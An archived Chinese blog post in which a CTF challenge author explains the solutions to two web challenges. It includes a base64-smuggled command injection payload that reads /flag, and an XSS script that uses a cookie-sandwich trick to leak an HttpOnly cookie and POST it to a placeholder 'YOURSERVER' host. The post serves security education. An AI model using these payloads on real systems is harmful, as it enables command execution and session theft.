---
title: N1CTF junior 2025 (2/2)出题小记
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/n1ctf-junior-2025
published_at: '2025-09-15'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: 这次出了两个web题，一个ping一个unfinished 其中ping是当半个签到用的，效果也还算符合预期 但是unfinished被非预期麻了 直接document.cookie也能泄露出cookies，不用绕httponly（因为打错字了...
  以下是wp ping 这题乍一看神似当初入门we
license: 版权归原作者所有
content_hash: sha256:b0b7bdca038e4544460e1c8eb86c35abec53011cf03d41d438d7e8c22ebafae1
---

> **原文标题**：N1CTF junior 2025 (2/2)出题小记
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/n1ctf-junior-2025>
> **发布日期**：2025-09-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-09-15*

更新于
*2025-09-
16*

作者
*ENOCH*

*17~23 分钟*
阅读

这次出了两个web题，一个ping一个unfinished

其中ping是当半个签到用的，效果也还算符合预期

但是unfinished被非预期麻了

直接`document.cookie`也能泄露出cookies，不用绕httponly（因为打错字了...

![](./images/01.webp)

以下是wp

## **ping**

这题乍一看神似当初入门web做的命令拼接

不过真的当单纯的命令拼接做的时候就会发现，这过滤几乎不可能绕过

```python
def run_ping(ip_base64):
    try:
        decoded_ip = base64.b64decode(ip_base64).decode('utf-8')
        if not re.match(r'^\d+\.\d+\.\d+\.\d+$', decoded_ip):
            return False
        if decoded_ip.count('.') != 3:
            return False

        if not all(0 <= int(part) < 256 for part in decoded_ip.split('.')):
            return False
        if not ipaddress.ip_address(decoded_ip):
            return False
        if len(decoded_ip) > 15:
            return False
        if not re.match(r'^[A-Za-z0-9+/=]+$', ip_base64):
            return False
    except Exception as e:
        return False
    command = f"""echo "ping -c 1 $(echo '{ip_base64}' | base64 -d)" | sh"""
​
    try:
        process = subprocess.run(
            command,
            shell=True,
            check=True,
            capture_output=True,
            text=True
        )
        return process.stdout
    except Exception as e:
        return False
```

但是注意到命令的构建方式`echo "ping -c 1 $(echo '{ip_base64}' | base64 -d)" | sh`

这里是将用户传入的base64用linux解码后拼接起来执行，然而过滤是先用python解码后过滤

这里便存在一个解析差异

python的base64库在解析时遇到字符串中间含有=的，会根据情况有不同的行为，我们可以通过在字符串的base64编码末尾加入base64来测试

```python
import base64
​
text = ['SGVsbG8=SGVsbG8=', # Hello
        'RU5PQ0g=RU5PQ0g=', # ENOCH
        'Q1RGQ1RG',         # CTF
        'R29vZA==R29vZA==', # Good
        ]
​
for item in text:
    print(base64.b64decode(item))
```

输出则是

```
b'Hello'
b'ENOCH'
b'CTFCTF'
b'Good'
```

可以看到，python遇到字符换中有`=`会倾向于终止解析（在不同情况下，例如直接在完整base64中插入`=`，会出现不同的行为，可自行探索）

但是同样的情况，在linux下则不同

```
text="SGVsbG8=SGVsbG8= RU5PQ0g=RU5PQ0g= Q1RGQ1RG R29vZA==R29vZA=="
​
for item in $text
do
  echo "-------------------------------------"
  printf "  输入 ▸ %s\n" "$item"
  printf "  输出 ▸ "
  echo "$item" | base64 -d
  echo ""
done
```

输出则是

```
-------------------------------------
  输入 ▸ SGVsbG8=SGVsbG8=
  输出 ▸ HelloHello
-------------------------------------
  输入 ▸ RU5PQ0g=RU5PQ0g=
  输出 ▸ ENOCHENOCH
-------------------------------------
  输入 ▸ Q1RGQ1RG
  输出 ▸ CTFCTF
-------------------------------------
  输入 ▸ R29vZA==R29vZA==
  输出 ▸ GoodGood
```

可以看到这里全部都解析了两次，也就是说linux的base64遇到字符串中的=，会将其从中间拆开后分别解析。

利用这个特性，我们只需要发送两段base64，其中第一段的base64格式结尾有`=`，第二段则是正常的命令拼接

例如前半段是`0.0.0.0`后半段是`;ls`，拼接后则是`MC4wLjAuMA==O2xz`，然后将其以json格式发送即可看到命令回显

获取flag：

```
{
  "ip_base64": "MC4wLjAuMA==O2NhdCAvZmxhZw=="
}
```

## **Unfinished**

题目实现了一个用户注册登录，更新bio并交给bot预览的功能

不过由于`/api/bio`会检验`current_user.username == username`

```python
@app.route("/api/bio/<string:username>", methods=["GET"])
@login_required
def get_user_bio(username):
    if not current_user.username == username:
        return "Unauthorized", 401
    user = USERS_DB.get(username)
    if not user:
        return "User not found.", 404
    return user.bio
```

事实上bot并不能成功访问到用户的bio，因此这个功能不开放使用，并且将nginx配置为不允许访问`/api/bio/`端口

```
location / {
    proxy_pass http://127.0.0.1:5000;
}
​
location /api/bio/ {
    return 403;
}
​
location ~ \.(css|js)$ {
    proxy_pass http://127.0.0.1:5000;
    proxy_ignore_headers Vary;
    proxy_cache static_cache;
    proxy_cache_valid 200 10m;
}
```

但是由于nginx的规则是正则大于路径匹配，因此只需要将用户名设置为xxx.css即可让bot成功访问xxx.css用户的bio，并且由于缓存功能，这里也会绕过对登录的限制

现在问题就是如何获取一个httponly的cookie了

```
context.add_cookies([{
    'name': 'flag',
    'value': flag_value,
    'domain': 'localhost',
    'path': '/',
    'httponly': True
}])
```

我们可以使用三明治攻击

原理是利用cookie的值里可以带上引号，然而浏览器发送cookies的时候并不会对引号做额外的处理

如果有一个能控制并回显的cookie，用引号开头，并且设置另一个cookie用引号结尾，发送的请求头就类似于

`Cookie: cookie1="1; cookie2=2"`

然而此时后端解析时，会认为只有一个cookie1，值为`1; cookie2=2`

如果能对cookie进行排列，将httponly的cookie排列在中间，那么便能将其泄露

这里选用端口`/ticket`，会显示一个叫ticket的cookie。另外，我们需要排序，可以通过设置cookie的path来改变cookies发送时的顺序

最后写个脚本

```
<script>
  document.cookie = 'ticket="1; path=/ticket';
  document.cookie = 'flag2=2"; path=/';

  fetch("/ticket").then(r=>r.text()).then(t=>{let m=t.match(/flag\{[^}]+\}/);m&&fetch("http://YOURSERVER/",{method:"POST",body:"flag="+m[0]})});
</script>
```

这样子设置cookies之后，浏览器发送的请求头便类似于

`Cookie: ticket="1; flag=flag{fake}; flag2=2"`，回显中会出现flag，然后便可以提取后发送出去

将脚本设置为bio然后手动访问一遍`/api/bio/xxx.css`来缓存，最后提交给bot访问即可

[wp,](/categories/wp)
[文章](/categories/article)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

HTB-Sattrack](/archives/htb-sattrack)
[上一篇

hackthebox Pod Diagnostics](/archives/hackthebox-pod-diagnostics)
